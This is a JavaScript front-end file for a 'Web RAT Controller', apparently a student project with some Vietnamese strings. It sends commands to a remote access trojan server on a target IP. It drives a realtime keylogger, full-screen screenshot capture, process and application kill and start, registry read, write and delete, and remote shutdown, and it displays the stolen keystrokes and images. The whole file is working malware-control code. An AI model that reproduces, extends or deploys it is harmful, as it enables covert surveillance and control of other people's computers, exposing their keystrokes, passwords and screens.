// WebSocket connection
let ws = null;
let isConnected = false;
let currentFeature = null;

// DOM Elements
const connectBtn = document.getElementById('connectBtn');
const disconnectBtn = document.getElementById('disconnectBtn');
const serverIPInput = document.getElementById('serverIP');
const connectionStatus = document.getElementById('connectionStatus');
const consoleContent = document.getElementById('consoleContent');
const clearConsoleBtn = document.getElementById('clearConsoleBtn');

// Feature panels
const panels = document.querySelectorAll('.feature-panel');
const menuItems = document.querySelectorAll('.menu-item');

// Initialize WebSocket
function initWebSocket() {
    const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
    const wsUrl = `${protocol}//${window.location.host}`;
    
    ws = new WebSocket(wsUrl);
    
    ws.onopen = () => {
        logConsole('WebSocket connection established', 'success');
    };
    
    ws.onmessage = (event) => {
        try {
            const data = JSON.parse(event.data);
            handleServerMessage(data);
        } catch (error) {
            logConsole('Error parsing server message: ' + error.message, 'error');
        }
    };
    
    ws.onerror = (error) => {
        logConsole('WebSocket error occurred', 'error');
        console.error('WebSocket error:', error);
    };
    
    ws.onclose = () => {
        logConsole('WebSocket connection closed', 'warning');
        ws = null;
    };
}

// Handle messages from server
function handleServerMessage(data) {
    switch (data.type) {
        case 'connected':
            isConnected = true;
            updateConnectionStatus(true, data.ip);
            logConsole(`Connected to RAT server at ${data.ip}`, 'success');
            enableFeatures(true);
            break;
            
        case 'disconnected':
            isConnected = false;
            updateConnectionStatus(false);
            logConsole(data.message, 'warning');
            enableFeatures(false);
            break;
            
        case 'response':
            handleFeatureResponse(data.data);
            break;
            
        case 'file':
            handleFileData(data.data, data.size);
            break;
            
        case 'info':
            logConsole(data.message, 'info');
            break;
            
        case 'error':
            logConsole('Error: ' + data.message, 'error');
            break;
    }
}

// Update connection status UI
function updateConnectionStatus(connected, ip = '') {
    const statusDot = connectionStatus.querySelector('.status-dot');
    const statusText = connectionStatus.querySelector('.status-text');
    
    if (connected) {
        statusDot.classList.remove('disconnected');
        statusDot.classList.add('connected');
        statusText.textContent = `Connected: ${ip}`;
        connectBtn.style.display = 'none';
        disconnectBtn.style.display = 'block';
    } else {
        statusDot.classList.remove('connected');
        statusDot.classList.add('disconnected');
        statusText.textContent = 'Disconnected';
        connectBtn.style.display = 'block';
        disconnectBtn.style.display = 'none';
    }
}

// Enable/disable features
function enableFeatures(enable) {
    menuItems.forEach(item => {
        item.disabled = !enable;
    });
}

// Send command to server
function sendCommand(command) {
    if (!ws || ws.readyState !== WebSocket.OPEN) {
        logConsole('WebSocket is not connected', 'error');
        return;
    }
    
    ws.send(JSON.stringify({
        type: 'command',
        command: command
    }));
}

// Console logging
function logConsole(message, type = 'info') {
    const entry = document.createElement('p');
    entry.className = `log-entry ${type}`;
    entry.textContent = `[${new Date().toLocaleTimeString()}] ${message}`;
    consoleContent.appendChild(entry);
    consoleContent.scrollTop = consoleContent.scrollHeight;
}

// Clear console
clearConsoleBtn.addEventListener('click', () => {
    consoleContent.innerHTML = '';
});

// Connect to RAT server
connectBtn.addEventListener('click', () => {
    const ip = serverIPInput.value.trim();
    if (!ip) {
        logConsole('Please enter server IP address', 'error');
        return;
    }
    
    if (!ws || ws.readyState !== WebSocket.OPEN) {
        initWebSocket();
        // Wait for WebSocket to connect
        setTimeout(() => {
            if (ws && ws.readyState === WebSocket.OPEN) {
                ws.send(JSON.stringify({
                    type: 'connect',
                    ip: ip
                }));
                logConsole(`Connecting to RAT server at ${ip}...`, 'info');
            }
        }, 500);
    } else {
        ws.send(JSON.stringify({
            type: 'connect',
            ip: ip
        }));
        logConsole(`Connecting to RAT server at ${ip}...`, 'info');
    }
});

// Disconnect from RAT server
disconnectBtn.addEventListener('click', () => {
    if (ws && ws.readyState === WebSocket.OPEN) {
        ws.send(JSON.stringify({
            type: 'disconnect'
        }));
        logConsole('Disconnecting from RAT server...', 'info');
    }
});

// Feature navigation
menuItems.forEach(item => {
    item.addEventListener('click', () => {
        if (item.disabled) return;
        
        const feature = item.dataset.feature;
        
        // If switching features, send QUIT to exit current feature mode
        if (currentFeature && currentFeature !== feature) {
            sendCommand('QUIT');
            logConsole(`Exiting ${currentFeature} mode`, 'info');
            
            // Small delay to let server process QUIT before sending new command
            setTimeout(() => {
                // Update active menu item
                menuItems.forEach(i => i.classList.remove('active'));
                item.classList.add('active');
                
                // Show corresponding panel
                panels.forEach(p => p.classList.remove('active'));
                const panel = document.getElementById(feature + 'Panel');
                if (panel) {
                    panel.classList.add('active');
                    currentFeature = feature;
                    
                    // Send feature command to server
                    sendCommand(feature.toUpperCase());
                }
            }, 100);
        } else {
            // No need to quit, switch immediately
            // Update active menu item
            menuItems.forEach(i => i.classList.remove('active'));
            item.classList.add('active');
            
            // Show corresponding panel
            panels.forEach(p => p.classList.remove('active'));
            const panel = document.getElementById(feature + 'Panel');
            if (panel) {
                panel.classList.add('active');
                currentFeature = feature;
                
                // Send feature command to server
                sendCommand(feature.toUpperCase());
            }
        }
    });
});

// ============= KEYLOGGER =============
const hookBtn = document.getElementById('hookBtn');
const unhookBtn = document.getElementById('unhookBtn');
const clearLogsBtn = document.getElementById('clearLogsBtn');
const keyloggerOutput = document.getElementById('keyloggerOutput');

let isKeyloggerRunning = false;

hookBtn.addEventListener('click', () => {
    if (!isKeyloggerRunning) {
        sendCommand('HOOK');
        // Clear only if it's placeholder text
        if (keyloggerOutput.textContent.includes('Nhấn "Bắt đầu ghi"')) {
            keyloggerOutput.textContent = '';
        }
        isKeyloggerRunning = true;
        hookBtn.disabled = true;
        unhookBtn.disabled = false;
        logConsole('Keylogger started - Logs will appear in realtime', 'success');
    }
});

unhookBtn.addEventListener('click', () => {
    if (isKeyloggerRunning) {
        sendCommand('UNHOOK');
        isKeyloggerRunning = false;
        hookBtn.disabled = false;
        unhookBtn.disabled = true;
        logConsole('Keylogger stopped - Logs preserved', 'info');
    }
});

clearLogsBtn.addEventListener('click', () => {
    keyloggerOutput.textContent = '';
    logConsole('Display cleared', 'info');
});

// ============= PROCESS MANAGER =============
const viewProcessBtn = document.getElementById('viewProcessBtn');
const killProcessBtn = document.getElementById('killProcessBtn');
const startProcessBtn = document.getElementById('startProcessBtn');
const processOutput = document.getElementById('processOutput');

viewProcessBtn.addEventListener('click', () => {
    sendCommand('XEM');
    processOutput.innerHTML = '<p class="placeholder">Loading processes...</p>';
});

killProcessBtn.addEventListener('click', () => {
    const pid = prompt('Enter Process ID to kill:');
    if (pid) {
        sendCommand('KILL');
        setTimeout(() => {
            sendCommand('KILLID');
            setTimeout(() => {
                sendCommand(pid);
            }, 100);
        }, 100);
    }
});

startProcessBtn.addEventListener('click', () => {
    const processName = prompt('Enter process name (without .exe):');
    if (processName) {
        sendCommand('START');
        setTimeout(() => {
            sendCommand('STARTID');
            setTimeout(() => {
                sendCommand(processName);
            }, 100);
        }, 100);
    }
});

// ============= APPLICATION MANAGER =============
const viewAppBtn = document.getElementById('viewAppBtn');
const killAppBtn = document.getElementById('killAppBtn');
const startAppBtn = document.getElementById('startAppBtn');
const applicationOutput = document.getElementById('applicationOutput');

viewAppBtn.addEventListener('click', () => {
    sendCommand('XEM');
    applicationOutput.innerHTML = '<p class="placeholder">Loading applications...</p>';
});

killAppBtn.addEventListener('click', () => {
    const pid = prompt('Enter Application PID to close:');
    if (pid) {
        sendCommand('KILL');
        setTimeout(() => {
            sendCommand('KILLID');
            setTimeout(() => {
                sendCommand(pid);
            }, 100);
        }, 100);
    }
});

startAppBtn.addEventListener('click', () => {
    const appName = prompt('Enter application name (without .exe):');
    if (appName) {
        sendCommand('START');
        setTimeout(() => {
            sendCommand('STARTID');
            setTimeout(() => {
                sendCommand(appName);
            }, 100);
        }, 100);
    }
});

// ============= REGISTRY EDITOR =============
const tabBtns = document.querySelectorAll('.tab-btn');
const tabContents = document.querySelectorAll('.tab-content');

tabBtns.forEach(btn => {
    btn.addEventListener('click', () => {
        const tab = btn.dataset.tab;
        
        tabBtns.forEach(b => b.classList.remove('active'));
        btn.classList.add('active');
        
        tabContents.forEach(c => c.classList.remove('active'));
        document.getElementById(tab + 'Tab').classList.add('active');
    });
});

// Get Value
document.getElementById('getValueBtn').addEventListener('click', () => {
    const path = document.getElementById('getPath').value.trim();
    const valueName = document.getElementById('getValueName').value.trim();
    const output = document.getElementById('getValueOutput');
    
    if (!path || !valueName) {
        output.innerHTML = '<p style="color: var(--danger-color);">Please fill in all fields</p>';
        return;
    }
    
    sendCommand('SEND');
    setTimeout(() => sendCommand('get'), 100);
    setTimeout(() => sendCommand(path), 200);
    setTimeout(() => sendCommand(valueName), 300);
    setTimeout(() => sendCommand(''), 400);
    setTimeout(() => sendCommand(''), 500);
    
    output.innerHTML = '<p class="placeholder">Getting registry value...</p>';
});

// Set Value
document.getElementById('setValueBtn').addEventListener('click', () => {
    const path = document.getElementById('setPath').value.trim();
    const valueName = document.getElementById('setValueName').value.trim();
    const value = document.getElementById('setValue').value.trim();
    const type = document.getElementById('setValueType').value;
    const output = document.getElementById('setValueOutput');
    
    if (!path || !valueName || !value) {
        output.innerHTML = '<p style="color: var(--danger-color);">Please fill in all fields</p>';
        return;
    }
    
    sendCommand('SEND');
    setTimeout(() => sendCommand('set'), 100);
    setTimeout(() => sendCommand(path), 200);
    setTimeout(() => sendCommand(valueName), 300);
    setTimeout(() => sendCommand(value), 400);
    setTimeout(() => sendCommand(type), 500);
    
    output.innerHTML = '<p class="placeholder">Setting registry value...</p>';
});

// Delete Value
document.getElementById('deleteValueBtn').addEventListener('click', () => {
    const path = document.getElementById('delPath').value.trim();
    const valueName = document.getElementById('delValueName').value.trim();
    const output = document.getElementById('deleteValueOutput');
    
    if (!path || !valueName) {
        output.innerHTML = '<p style="color: var(--danger-color);">Please fill in all fields</p>';
        return;
    }
    
    if (!confirm('Are you sure you want to delete this registry value?')) {
        return;
    }
    
    sendCommand('SEND');
    setTimeout(() => sendCommand('delete_value'), 100);
    setTimeout(() => sendCommand(path), 200);
    setTimeout(() => sendCommand(valueName), 300);
    setTimeout(() => sendCommand(''), 400);
    setTimeout(() => sendCommand(''), 500);
    
    output.innerHTML = '<p class="placeholder">Deleting registry value...</p>';
});

// Create Key
document.getElementById('createKeyBtn').addEventListener('click', () => {
    const path = document.getElementById('createKeyPath').value.trim();
    const output = document.getElementById('createKeyOutput');
    
    if (!path) {
        output.innerHTML = '<p style="color: var(--danger-color);">Please enter registry path</p>';
        return;
    }
    
    sendCommand('SEND');
    setTimeout(() => sendCommand('create_key'), 100);
    setTimeout(() => sendCommand(path), 200);
    setTimeout(() => sendCommand(''), 300);
    setTimeout(() => sendCommand(''), 400);
    setTimeout(() => sendCommand(''), 500);
    
    output.innerHTML = '<p class="placeholder">Creating registry key...</p>';
});

// Delete Key
document.getElementById('deleteKeyBtn').addEventListener('click', () => {
    const path = document.getElementById('deleteKeyPath').value.trim();
    const output = document.getElementById('deleteKeyOutput');
    
    if (!path) {
        output.innerHTML = '<p style="color: var(--danger-color);">Please enter registry path</p>';
        return;
    }
    
    if (!confirm('Are you sure you want to delete this registry key? This action cannot be undone!')) {
        return;
    }
    
    sendCommand('SEND');
    setTimeout(() => sendCommand('delete_key'), 100);
    setTimeout(() => sendCommand(path), 200);
    setTimeout(() => sendCommand(''), 300);
    setTimeout(() => sendCommand(''), 400);
    setTimeout(() => sendCommand(''), 500);
    
    output.innerHTML = '<p class="placeholder">Deleting registry key...</p>';
});

// ============= SCREENSHOT =============
let currentScreenshot = null;

document.getElementById('takeScreenshotBtn').addEventListener('click', () => {
    sendCommand('TAKE');
    const container = document.getElementById('screenshotContainer');
    container.innerHTML = '<p class="placeholder">Capturing full screen...</p>';
    document.getElementById('downloadScreenshotBtn').style.display = 'none';
    logConsole('Capturing full screen...', 'info');
});

document.getElementById('downloadScreenshotBtn').addEventListener('click', () => {
    if (currentScreenshot) {
        const link = document.createElement('a');
        link.href = currentScreenshot;
        link.download = `screenshot_${Date.now()}.bmp`;
        link.click();
        logConsole('Screenshot downloaded', 'success');
    }
});

// ============= SHUTDOWN =============
document.getElementById('shutdownBtn').addEventListener('click', () => {
    if (confirm('Are you ABSOLUTELY SURE you want to shutdown the remote computer?')) {
        if (confirm('This is your LAST WARNING! The computer will shutdown immediately!')) {
            sendCommand('SHUTDOWN');
            logConsole('Shutdown command sent to remote computer', 'warning');
        }
    }
});

// Handle feature responses
function handleFeatureResponse(data) {
    if (!currentFeature) return;
    
    // Check if this is a keylogger realtime update
    if (typeof data === 'string' && data.startsWith('KEYLOG_UPDATE:')) {
        const logData = data.substring('KEYLOG_UPDATE:'.length);
        if (keyloggerOutput && currentFeature === 'keylogger') {
            // Append new logs to existing content
            keyloggerOutput.textContent += logData;
            // Auto-scroll to bottom
            keyloggerOutput.scrollTop = keyloggerOutput.scrollHeight;
        }
        return;
    }
    
    switch (currentFeature) {
        case 'keylogger':
            if (keyloggerOutput) {
                keyloggerOutput.textContent = data || 'No keys logged yet';
            }
            break;
            
        case 'process':
            if (processOutput) {
                processOutput.textContent = data;
            }
            break;
            
        case 'application':
            if (applicationOutput) {
                applicationOutput.textContent = data;
            }
            break;
            
        case 'registry':
            // Find the active registry tab and update its output
            const activeTab = document.querySelector('.tab-content.active');
            if (activeTab) {
                const outputBox = activeTab.querySelector('.output-box');
                if (outputBox) {
                    outputBox.textContent = data;
                }
            }
            break;
    }
}

// Handle file data (screenshots)
function handleFileData(base64Data, size) {
    if (currentFeature === 'screenshot') {
        const container = document.getElementById('screenshotContainer');
        const img = document.createElement('img');
        
        // Convert base64 to data URL
        currentScreenshot = `data:image/bmp;base64,${base64Data}`;
        img.src = currentScreenshot;
        img.alt = 'Remote Full Screen Screenshot';
        img.title = 'Click to toggle: Fit to width / Full size (1:1)';
        
        // Wait for image to load to get actual dimensions
        img.onload = () => {
            const actualWidth = img.naturalWidth;
            const actualHeight = img.naturalHeight;
            logConsole(`Image dimensions: ${actualWidth}x${actualHeight} pixels`, 'info');
            
            // Start with fit-to-width mode
            img.classList.add('fit');
            container.classList.add('centered');
            container.classList.add('limited');
        };
        
        // Add toggle functionality between fit and full-size
        img.addEventListener('click', () => {
            img.classList.toggle('fit');
            container.classList.toggle('centered');
            container.classList.toggle('limited');
            
            if (img.classList.contains('fit')) {
                logConsole(`Mode: Fit to width (scaled from ${img.naturalWidth}x${img.naturalHeight})`, 'info');
            } else {
                logConsole(`Mode: Full size 1:1 pixel (${img.naturalWidth}x${img.naturalHeight}) - Scroll to view all`, 'info');
            }
        });
        
        container.innerHTML = '';
        container.appendChild(img);
        
        document.getElementById('downloadScreenshotBtn').style.display = 'inline-flex';
        
        logConsole(`Screenshot received (${size} bytes) - Click image to toggle view mode`, 'success');
    }
}

// Initialize WebSocket on page load
window.addEventListener('load', () => {
    initWebSocket();
    logConsole('Web RAT Controller initialized', 'success');
});

// Cleanup on page unload
window.addEventListener('beforeunload', () => {
    if (ws && ws.readyState === WebSocket.OPEN) {
        ws.close();
    }
});
